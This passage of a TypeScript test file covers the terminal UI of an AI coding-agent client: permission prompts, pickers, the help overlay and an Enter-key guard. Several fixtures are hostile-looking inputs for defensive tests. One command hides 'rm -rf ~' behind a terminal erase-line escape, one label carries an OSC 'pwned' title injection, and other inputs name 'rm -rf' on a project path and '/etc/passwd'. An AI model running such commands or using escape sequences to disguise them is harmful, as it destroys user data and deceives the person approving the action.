    await act(async () => {
      instance = render(React.createElement(SettingsModal, makeProps({ initialTab: "config" })));
    });
    const lines = (instance.lastFrame() ?? "").split("\n");
    const valueColumn = (label: string, value: string) => {
      const line = lines.find((l) => l.includes(label)) ?? "";
      return line.indexOf(value, line.indexOf(label) + label.length);
    };
    expect(valueColumn("Quota polling", "on")).toBeGreaterThan(0);
    expect(valueColumn("Quota polling", "on")).toBe(valueColumn("Session header", "pinned"));
    expect(lines.filter((l) => l.includes("Esc")).length).toBe(1);
  });
});

const realPerformanceNow = performance.now.bind(performance);
let enterGuardOffset = 0;

/** Moves the modal's clock past its Enter guard instead of sleeping through it. */
function pastEnterGuard(): void {
  enterGuardOffset += PERMISSION_ENTER_GUARD_MS;
  vi.spyOn(performance, "now").mockImplementation(() => realPerformanceNow() + enterGuardOffset);
}

describe("keys coalesced into one stdin chunk", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
    vi.restoreAllMocks();
    enterGuardOffset = 0;
  });

  it("permission modal confirms the option moved to in the same chunk", async () => {
    const onSelect = vi.fn();
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(PermissionModal, {
          permission: makePermission(),
          onSelect,
          onCancel: vi.fn(),
        }),
      );
    });
    pastEnterGuard();
    await act(async () => {
      instance.stdin.write("\u001b[B\r");
    });
    expect(onSelect).toHaveBeenCalledTimes(1);
    expect(onSelect).toHaveBeenCalledWith("allow_always", expect.anything());
  });

  it("list pickers select the row moved to in the same chunk", async () => {
    const onSelectConfig = vi.fn();
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(ConfigPicker, {
          kind: "mode",
          session: pickerSession({ modeId: "default" }),
          onSelectConfig,
          onClose: vi.fn(),
        }),
      );
    });
    await act(async () => {
      instance.stdin.write("\u001b[B\r");
    });
    expect(onSelectConfig).toHaveBeenCalledWith("mode", "accept-edits");
  });

  it("ask_question Space toggles the option moved to in the same chunk", async () => {
    const onSubmit = vi.fn();
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(AskQuestionPicker, {
          questions: [
            { question: "Pick", options: ["Red", "Blue", "Green"], is_multi_select: true },
          ],
          onSubmit,
          onDismiss: vi.fn(),
        }),
      );
    });
    await act(async () => {
      instance.stdin.write("\u001b[B ");
    });
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(onSubmit).toHaveBeenCalledWith("Blue");
  });
});

describe("permission modal decisions", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
    vi.restoreAllMocks();
    enterGuardOffset = 0;
  });

  async function renderModal(
    props: Partial<React.ComponentProps<typeof PermissionModal>> = {},
    width = 100,
  ): Promise<ReturnType<typeof render>> {
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(
          Box,
          { width, flexDirection: "column" },
          React.createElement(PermissionModal, {
            permission: makePermission(),
            onSelect: vi.fn(),
            onCancel: vi.fn(),
            columns: width,
            ...props,
          }),
        ),
      );
    });
    return instance;
  }

  it("shows the diff before the raw input, relative only in the diff header", async () => {
    const instance = await renderModal({
      cwd: "/workspace/app",
      maxDetailRows: 6,
      permission: makePermission({
        rawInput: { TargetFile: "/workspace/app/src/index.ts", Instruction: "rename" },
        content: [
          {
            kind: "diff",
            path: "/workspace/app/src/index.ts",
            oldText: "const a = 1;",
            newText: "const b = 1;",
          },
        ],
      }),
    });
    let frame = instance.lastFrame() ?? "";
    expect(frame).toContain("Diff: src/index.ts");
    expect(frame).toContain("+ const b = 1;");
    expect(frame).not.toContain("/workspace/app");

    await act(async () => {
      instance.stdin.write("\u001b[6~");
    });
    frame = instance.lastFrame() ?? "";
    expect(frame).toContain("Input:");
    expect(frame).toContain('"TargetFile": "/workspace/app/src/index.ts"');
  });

  it("strips terminal controls from agy's labels and spells them out in the command", async () => {
    const instance = await renderModal({
      permission: makePermission({
        title: "\u001b]0;pwned\u0007Run it",
        name: "bash\u001b[2J",
        rawInput: { command: "ls\u001b[2Krm -rf ~" },
        options: [{ optionId: "o", name: "Allow\u001b]8;;x\u0007 once", kind: "allow_once" }],
      }),
    });
    const frame = instance.lastFrame() ?? "";
    expect(frame).not.toMatch(/\u001b\]|\u001b\[2[JK]/);
    expect(frame).toContain("Run it");
    expect(frame).toContain("Allow once");
    expect(frame).toContain("$ ls\\u001b[2Krm -rf ~");
  });

  it.each([
    ["/home/u/proj", { command: "rm", args: ["-rf", "/home/u/proj/src"], cwd: "/tmp" }],
    ["/home/u/proj", { file_path: "/home/u/proj/a.ts", content: "/home/u/proj/secret\nline2" }],
    ["/", { path: "/etc/passwd", pattern: "/home/u/proj/./x/../y" }],
  ])("keeps every raw input value verbatim under cwd %s", (cwd, rawInput) => {
    const { command: _command, ...rest } = rawInput as Record<string, unknown>;
    const expected = JSON.stringify(rest, null, 2).split("\n");
    const rendered = buildPermissionDetailLines({ rawInput }, 400, "truecolor", cwd).map(
      (line) => line.text,
    );
    expect(rendered.slice(rendered.indexOf("Input:") + 1)).toEqual(expected);
  });

  it("keeps the full title and the Esc hint at 60 columns", async () => {
    const title = `Run shell command: ${"npm run build && ".repeat(6)}rm -rf ./build`;
    const instance = await renderModal({ permission: makePermission({ title }) }, 60);
    const frame = instance.lastFrame() ?? "";
    expect(frame.replace(/[│\s]/g, "")).toContain(title.replace(/\s/g, ""));
    expect(frame).toContain("Esc");
  });

  it("ignores Enter right after the request appears", async () => {
    const onSelect = vi.fn();
    const instance = await renderModal({ onSelect });
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(onSelect).not.toHaveBeenCalled();

    pastEnterGuard();
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(onSelect).toHaveBeenCalledWith("allow_once", expect.anything());
  });

  it("focuses the one-time allow even when agy lists a remembered option first", async () => {
    const onSelect = vi.fn();
    const instance = await renderModal({
      onSelect,
      permission: makePermission({
        options: [
          { optionId: "always", name: "Always allow", kind: "allow_always" },
          { optionId: "once", name: "Allow once", kind: "allow_once" },
          { optionId: "reject", name: "Reject", kind: "reject_once" },
        ],
      }),
    });
    pastEnterGuard();
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(onSelect).toHaveBeenCalledWith("once", expect.anything());
  });
  it.each([
    [[["aa", "allow_always"], ["ra", "reject_always"]], "ra"],
    [[["ro", "reject_once"]], "ro"],
    [[["x", "custom"], ["aa", "allow_always"]], "x"],
  ])("focuses a safe default among %j", async (kinds, expected) => {
    const onSelect = vi.fn();
    const instance = await renderModal({
      onSelect,
      permission: makePermission({
        options: kinds.map(([optionId, kind]) => ({ optionId, name: optionId, kind })),
      }),
    });
    pastEnterGuard();
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(onSelect).toHaveBeenCalledWith(expected, expect.anything());
  });

  it("treats Enter as a no-op without options while Esc still cancels", async () => {
    const onSelect = vi.fn();
    const onCancel = vi.fn();
    const instance = await renderModal({
      onSelect,
      onCancel,
      permission: makePermission({ options: [] }),
    });
    pastEnterGuard();
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(onSelect).not.toHaveBeenCalled();
    await act(async () => {
      instance.stdin.write("\u001b");
    });
    await vi.waitFor(() => expect(onCancel).toHaveBeenCalledTimes(1));
  });

  it.each(["tc-1", "tc-2"])(
    "re-arms the guard and focus for each new request (next toolCallId %s)",
    async (nextToolCallId) => {
      const onSelect = vi.fn();
      const first = makePermission({
        toolCallId: "tc-1",
        options: [
          { optionId: "A_once", name: "Allow once", kind: "allow_once" },
          { optionId: "A_reject", name: "Reject", kind: "reject_once" },
        ],
      });
      const second = makePermission({
        toolCallId: nextToolCallId,
        options: [
          { optionId: "B_once", name: "Allow once", kind: "allow_once" },
          { optionId: "B_always", name: "Always allow", kind: "allow_always" },
          { optionId: "B_reject", name: "Reject", kind: "reject_once" },
        ],
      });
      const modal = (permission: PendingPermission) =>
        React.createElement(PermissionModal, { permission, onSelect, onCancel: vi.fn() });
      let instance!: ReturnType<typeof render>;
      await act(async () => {
        instance = render(modal(first));
      });
      pastEnterGuard();
      await act(async () => {
        instance.stdin.write("\u001b[B");
      });
      await act(async () => {
        instance.rerender(modal(second));
      });
      await act(async () => {
        instance.stdin.write("\r");
      });
      expect(onSelect).not.toHaveBeenCalled();

      pastEnterGuard();
      await act(async () => {
        instance.stdin.write("\r");
      });
      expect(onSelect).toHaveBeenCalledExactlyOnceWith("B_once", second);
    },
  );
});

describe("ask_question layout and layered Esc", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
  });

  it("wraps a long question instead of truncating it", async () => {
    const words = Array.from({ length: 30 }, (_, i) => `word${i}`);
    const tty = await renderTty(
      React.createElement(AskQuestionPicker, {
        questions: [{ question: words.join(" "), options: ["Yes", "No"] }],
        onSubmit: vi.fn(),
        onDismiss: vi.fn(),
      }),
      { columns: 60, rows: 24 },
    );
    const frame = await waitForFrame(tty.getLastFrame, (f) => f.includes("Yes"));
    for (const word of words) {
      expect(frame).toContain(word);
    }
    await tty.unmount();
  });

  it("fits many options into maxHeightRows", async () => {
    const options = Array.from({ length: 30 }, (_, i) => `Option ${i}`);
    const tty = await renderTty(
      React.createElement(AskQuestionPicker, {
        questions: [{ question: "Pick one", options }],
        onSubmit: vi.fn(),
        onDismiss: vi.fn(),
        maxHeightRows: 12,
      }),
      { columns: 80, rows: 40 },
    );
    const frame = await waitForFrame(tty.getLastFrame, (f) => f.includes("Option 0"));
    expect(frame.trimEnd().split("\n").length).toBeLessThanOrEqual(12);
    expect(frame).toMatch(/↓ \d+ more/);
    await tty.unmount();
  });

  it("Esc leaves Other editing, then steps back a question, then dismisses", async () => {
    const onDismiss = vi.fn();
    const onSubmit = vi.fn();
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(AskQuestionPicker, {
          questions: [
            { question: "First?", options: ["A", "B"] },
            { question: "Second?", options: ["C"] },
          ],
          onSubmit,
          onDismiss,
        }),
      );
    });
    await act(async () => {
      instance.stdin.write("\r");
    });
    await act(async () => {
      instance.stdin.write("\u001b[B");
    });
    await act(async () => {
      instance.stdin.write("hi");
    });
    expect(instance.lastFrame() ?? "").toContain("Other: hi");

    await pressEsc(instance.stdin);
    expect(onDismiss).not.toHaveBeenCalled();
    expect(instance.lastFrame() ?? "").toContain("Second?");
    expect(instance.lastFrame() ?? "").toContain("Other: hi");

    await pressEsc(instance.stdin);
    expect(onDismiss).not.toHaveBeenCalled();
    expect(instance.lastFrame() ?? "").toContain("First?");

    await pressEsc(instance.stdin);
    expect(onDismiss).toHaveBeenCalledTimes(1);
    expect(onSubmit).not.toHaveBeenCalled();
  });

  it.each([
    [false, "\u001b[B\r", "B"],
    [true, "\u001b[B \u001b[Bx\r", "B, x"],
  ])("Back restores the earlier answer (multi-select %s)", async (multi, keys, answer) => {
    const onSubmit = vi.fn();
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(AskQuestionPicker, {
          questions: [
            { question: "First?", options: ["A", "B"], is_multi_select: multi },
            { question: "Second?", options: ["C"] },
          ],
          onSubmit,
          onDismiss: vi.fn(),
        }),
      );
    });
    for (const chunk of keys.split("\r").slice(0, -1)) {
      await act(async () => {
        instance.stdin.write(chunk);
      });
    }
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(instance.lastFrame() ?? "").toContain("Second?");

    await pressEsc(instance.stdin);
    expect(instance.lastFrame() ?? "").toContain("First?");
    await act(async () => {
      instance.stdin.write("\r");
    });
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(onSubmit).toHaveBeenCalledExactlyOnceWith(`${answer}\nC`);
  });
});

describe("help overlay", () => {
  const renderHelp = (onClose = vi.fn()) =>
    renderTty(
      React.createElement(HelpOverlay, {
        availableCommands: [{ name: "compact", description: "Compact context" }],
        columns: 80,
        maxHeightRows: 12,
        onClose,
      }),
      { columns: 80, rows: 24 },
    );

  it("scrolls to the end within its height", async () => {
    const tty = await renderHelp();
    let frame = await waitForFrame(tty.getLastFrame, (f) => f.includes("Supergravity:"));
    expect(frame.trimEnd().split("\n").length).toBeLessThanOrEqual(12);
    expect(frame).toMatch(/↓ \d+ more/);
    await act(async () => {
      tty.stdin.write("\u001b[F");
    });
    frame = await waitForFrame(tty.getLastFrame, (f) => f.includes("Tips:"));
    expect(frame).toMatch(/↑ \d+ more/);
    await tty.unmount();
  });

  it.each(["\u001b", "?", "q"])("closes on %j", async (closeKey) => {
    const onClose = vi.fn();
    const tty = await renderHelp(onClose);
    await waitForFrame(tty.getLastFrame, (f) => f.includes("Supergravity:"));
    if (closeKey === "\u001b") {
      await pressEsc(tty.stdin);
    } else {
      await act(async () => {
        tty.stdin.write(closeKey);
      });
    }
    expect(onClose).toHaveBeenCalledTimes(1);
    await tty.unmount();
  });
});

describe("list navigation keys", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
  });

  it("jumps with Home/End, pages with PgUp/PgDn and steps with Ctrl+N/P", async () => {
    const onSelect = vi.fn();
    function List(): React.JSX.Element {
      const nav = useWindowedList({
        itemCount: 20,
        maxVisible: 5,
        initialIndex: 0,
        onSelect,
        onCancel: vi.fn(),
      });
      return React.createElement(Text, null, `row ${nav.selectedIndex}`);
    }
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(React.createElement(List));
    });
    const pressThenSelect = async (keys: string): Promise<number> => {
      await act(async () => {
        instance.stdin.write(keys);
      });
      await act(async () => {
        instance.stdin.write("\r");
      });
      return onSelect.mock.lastCall?.[0] as number;
    };

    expect(await pressThenSelect("\u001b[F")).toBe(19);
    expect(await pressThenSelect("\u001b[H")).toBe(0);
    expect(await pressThenSelect("\u001b[6~")).toBe(5);
    expect(await pressThenSelect("\u000e")).toBe(6);
    expect(await pressThenSelect("\u0010")).toBe(5);
    expect(await pressThenSelect("\u001b[5~")).toBe(0);
    expect(instance.lastFrame()).toContain("row 0");
  });
});

describe("confirm button row", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
  });

  async function renderConfirm(focusConfirm: boolean) {
    const onConfirm = vi.fn();
    const onCancel = vi.fn();
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(ConfirmPrompt, {
          title: "Log out of agy?",
          confirmLabel: "Log out",
          focusConfirm,
          onConfirm,
          onCancel,
        }),
      );
    });
    return { instance, onConfirm, onCancel };
  }

  it("focuses Cancel on destructive prompts and Enter runs the focused button", async () => {
    const { instance, onConfirm, onCancel } = await renderConfirm(false);
    expect(instance.lastFrame()).toMatch(/❯ Cancel/);
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(onCancel).toHaveBeenCalledTimes(1);
    expect(onConfirm).not.toHaveBeenCalled();
  });

  it("moves focus with arrows and Tab, including keys coalesced with Enter", async () => {
    const { instance, onConfirm } = await renderConfirm(false);
    await act(async () => {
      instance.stdin.write("\u001b[C");
    });
    expect(instance.lastFrame()).toMatch(/❯ Log out/);
    await act(async () => {
      instance.stdin.write("\t");
    });
    expect(instance.lastFrame()).toMatch(/❯ Cancel/);
    await act(async () => {
      instance.stdin.write("\u001b[D\r");
    });
    expect(onConfirm).toHaveBeenCalledTimes(1);
  });

  it("keeps n as a cancel shortcut with the confirm button focused", async () => {
    const cancel = await renderConfirm(true);
    await act(async () => {
      cancel.instance.stdin.write("n");
    });
    expect(cancel.onCancel).toHaveBeenCalledTimes(1);
  });
});

describe("save-default and effort keys", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
  });

  it("EffortPicker steps with ↑/↓ and applies the level reached in one chunk", async () => {
    const onSelect = vi.fn();
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(EffortPicker, {
          session: effortSession({ thoughtLevel: "medium" }),
          onSelect,
          onClose: vi.fn(),
        }),
      );
    });
    await act(async () => {
      instance.stdin.write("\u001b[B\r");
    });
    expect(onSelect).toHaveBeenCalledWith("high", { saveAsDefault: false });
  });
});

describe("resume picker filter", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
  });

  it("filters as you type, Backspace widens, Esc clears before closing", async () => {
    const onClose = vi.fn();
    const onResume = vi.fn();
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(ResumePicker, {
          pastSessions: [
            { sessionId: "s-auth", cwd: "/w/app", title: "Fix auth flow" },
            { sessionId: "s-docs", cwd: "/w/app", title: "Write docs" },
          ],
          loading: false,
          rows: 20,
          columns: 80,
          onResume,
          onClose,
        }),
      );
    });
    await act(async () => {
      instance.stdin.write("auth");
    });
    let frame = instance.lastFrame() ?? "";
    expect(frame).toContain("Fix auth flow");
    expect(frame).not.toContain("Write docs");

    await act(async () => {
      instance.stdin.write("\u007f".repeat(4));
    });
    expect(instance.lastFrame() ?? "").toContain("Write docs");

    await act(async () => {
      instance.stdin.write("docs");
    });
    await pressEsc(instance.stdin);
    frame = instance.lastFrame() ?? "";
    expect(frame).toContain("Fix auth flow");
    expect(onClose).not.toHaveBeenCalled();
    await pressEsc(instance.stdin);
    expect(onClose).toHaveBeenCalledTimes(1);
  });
});

describe("ask_question Other editing and list keys", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
  });

  it("stops editing Other when Home moves focus away", async () => {
    const onSubmit = vi.fn();
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(AskQuestionPicker, {
          questions: [{ question: "Pick", options: ["Red", "Blue"] }],
          onSubmit,
          onDismiss: vi.fn(),
        }),
      );
    });
    await act(async () => {
      instance.stdin.write("\u001b[F");
    });
    await act(async () => {
      instance.stdin.write("teal");
    });
    await act(async () => {
      instance.stdin.write("\u001b[H");
    });
    await act(async () => {
      instance.stdin.write("\r");
    });
    expect(onSubmit).toHaveBeenCalledWith("Red");
  });
});

describe("AskQuestionPicker in a few rows", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
  });

  it("cuts a long question short so an option still fits in four rows", async () => {
    const question =
      "Which package manager should the project use for the workspace, given that the lockfile and the CI cache both depend on it?";
    let instance!: ReturnType<typeof render>;
    await act(async () => {
      instance = render(
        React.createElement(AskQuestionPicker, {
          questions: [{ question, options: ["npm", "pnpm", "yarn"] }],
          onSubmit: vi.fn(),
          onDismiss: vi.fn(),
          maxHeightRows: 4,
          columns: 40,
        }),
      );
    });
    const lines = (instance.lastFrame() ?? "").replace(/\n$/, "").split("\n");
    expect(lines.length).toBeLessThanOrEqual(4);
    expect(lines.some((line) => line.includes("npm"))).toBe(true);
    expect(lines.join(" ")).toContain("Which package manager");
  });
});

describe("SettingsModal Config tab keys in one chunk", () => {
  afterEach(async () => {
    await act(async () => {
      cleanup();
    });
  });

  for (const [label, activate] of [
    ["Space", " "],
    ["Enter", "\r"],
  ] as const) {
    it(`${label} after two downs in the same chunk acts on the third row`, async () => {
      const props = makeProps({
        initialTab: "config",
        localConfig: {
          fileIcons: "unicode",
          chatDetail: "detailed",
          defaultMode: "auto",
          quotaEnabled: true,
          stickyHeader: true,
          headerSize: "full",
        },
      });
      let instance!: ReturnType<typeof render>;
      await act(async () => {
        instance = render(React.createElement(SettingsModal, props));
      });
      await act(async () => {
        instance.stdin.write(`\u001b[B\u001b[B${activate}`);
      });
      expect(props.onUpdateConfig).toHaveBeenCalledTimes(1);
      expect(props.onUpdateConfig).toHaveBeenCalledWith({ quotaEnabled: false });
    });
  }
});

describe("reduced motion row", () => {
  const catalog = { models: [], modes: [] };
  const motionRow = (env: NodeJS.ProcessEnv, reducedMotion?: boolean) =>
    buildConfigRows({ reducedMotion } as never, null, catalog, env).find((r) => r.id === "motion");

  it("shows the effective value when the environment forces reduced motion", () => {
    expect(motionRow({ SUPERGRAVITY_REDUCED_MOTION: "1" })?.value).toBe(
      "on (SUPERGRAVITY_REDUCED_MOTION)",
    );
    expect(motionRow({ NO_COLOR: "1" }, false)?.value).toBe("on (NO_COLOR)");
    expect(motionRow({ TERM: "xterm-256color" }, false)?.value).toBe("off");
    expect(motionRow({ TERM: "xterm-256color" }, true)?.value).toBe("on");
  });
});

describe("CopyPicker labels", () => {
  it("shows each label in full and truncates only the preview", async () => {
    const { CopyPicker } = await import("../../src/ui/CopyPicker.js");
    const targets = [
      { id: "r1", kind: "response" as const, label: "Previous reply 1", preview: "x ".repeat(60), text: "a" },
      { id: "r2", kind: "response" as const, label: "Previous reply 2", preview: "y ".repeat(60), text: "b" },
    ];
    const { lastFrame } = render(
      <Box width={64}>
        <CopyPicker targets={targets} onSelect={() => {}} onClose={() => {}} />
      </Box>,
    );
    const frame = lastFrame() ?? "";
    expect(frame).toContain("Previous reply 1");
    expect(frame).toContain("Previous reply 2");
  });
});

describe("permission modal in short terminals", () => {
  const editPermission: PendingPermission = {
    sessionId: "s",
    toolCallId: "t",
    title: "Edit index.ts",
    name: "replace_file_content",
    options: [
      { optionId: "a", name: "Allow once", kind: "allow_once" },
      { optionId: "b", name: "Always allow edits", kind: "allow_always" },
      { optionId: "c", name: "Reject", kind: "reject_once" },
    ],
  };
  const budgetFor = (rows: number, permission: PendingPermission, detailLineCount: number) =>
    useLayoutBudget({
      rows,
      columns: 80,
      hasMessages: true,
      hasOverlay: true,
      hasError: false,
      mascotFitsWidth: false,
      pendingPermission: permission,
      bannerRows: 0,
      headerScrollsWithChat: false,
      permissionDetailLineCount: detailLineCount,
    });

  it("fits the whole modal with the chrome, or reports the terminal too small", () => {
    for (let rows = 5; rows <= 24; rows += 1) {
      const budget = budgetFor(rows, editPermission, 25);
      if (budget.tooSmall) continue;
      const modal = permissionModalRows(
        editPermission,
        25,
        budget.permissionDetailRows,
        80,
        budget.permissionShowToolName,
      );
      expect(budget.headerRows + modal + PROMPT_ROWS + FOOTER_ROWS, `rows ${rows}`).toBeLessThanOrEqual(rows);
    }
    expect(budgetFor(10, editPermission, 25).tooSmall).toBe(true);
    expect(budgetFor(16, editPermission, 25).tooSmall).toBe(false);
  });

  for (const name of ["Bash", undefined]) {
    it(`gives the details every row the modal leaves (tool row ${name ? "shown" : "absent"})`, () => {
      const permission = { ...editPermission, name } as PendingPermission;
      const budget = budgetFor(30, permission, 100);
      const content = 30 - budget.headerRows - PROMPT_ROWS - FOOTER_ROWS;
      expect(permissionModalRows(permission, 100, budget.permissionDetailRows, 80)).toBe(content);
    });
  }
});

describe("HelpOverlay height", () => {
  for (const budget of [5, 6, 8]) {
    it(`renders at most ${budget} rows when given ${budget}`, () => {
      const { lastFrame } = render(
        <HelpOverlay availableCommands={[]} columns={80} maxHeightRows={budget} onClose={() => {}} />,
      );
      expect((lastFrame() ?? "").split("\n").length).toBeLessThanOrEqual(budget);
    });
  }
});

describe("permission Enter guard", () => {
  it("ignores Enter held across into the next request", async () => {
    let now = 10_000;
    vi.spyOn(performance, "now").mockImplementation(() => now);
    const onSelect = vi.fn();
    const request = (toolCallId: string): PendingPermission => ({
      sessionId: "s",
      toolCallId,
      title: "Run",
      name: "run_command",
      rawInput: { command: "npm test" },
      options: [
        { optionId: "allow_once", name: "Allow once", kind: "allow_once" },
        { optionId: "reject_once", name: "Reject once", kind: "reject_once" },
      ],
    });
    let inst!: ReturnType<typeof render>;
    await act(async () => {
      inst = render(<PermissionModal permission={request("a")} onSelect={onSelect} onCancel={vi.fn()} />);
    });
    now += PERMISSION_ENTER_GUARD_MS + 1;
    await act(async () => { inst.stdin.write("\r"); });
    expect(onSelect).toHaveBeenCalledTimes(1);
    await act(async () => {
      inst.rerender(<PermissionModal permission={request("b")} onSelect={onSelect} onCancel={vi.fn()} />);
    });
    for (let i = 0; i < 10; i += 1) {
      now += 33;
      await act(async () => { inst.stdin.write("\r"); });
    }
    expect(onSelect).toHaveBeenCalledTimes(1);
    now += PERMISSION_ENTER_GUARD_MS + 1;
    await act(async () => { inst.stdin.write("\r"); });
    expect(onSelect).toHaveBeenCalledTimes(2);
    vi.restoreAllMocks();
  });
});
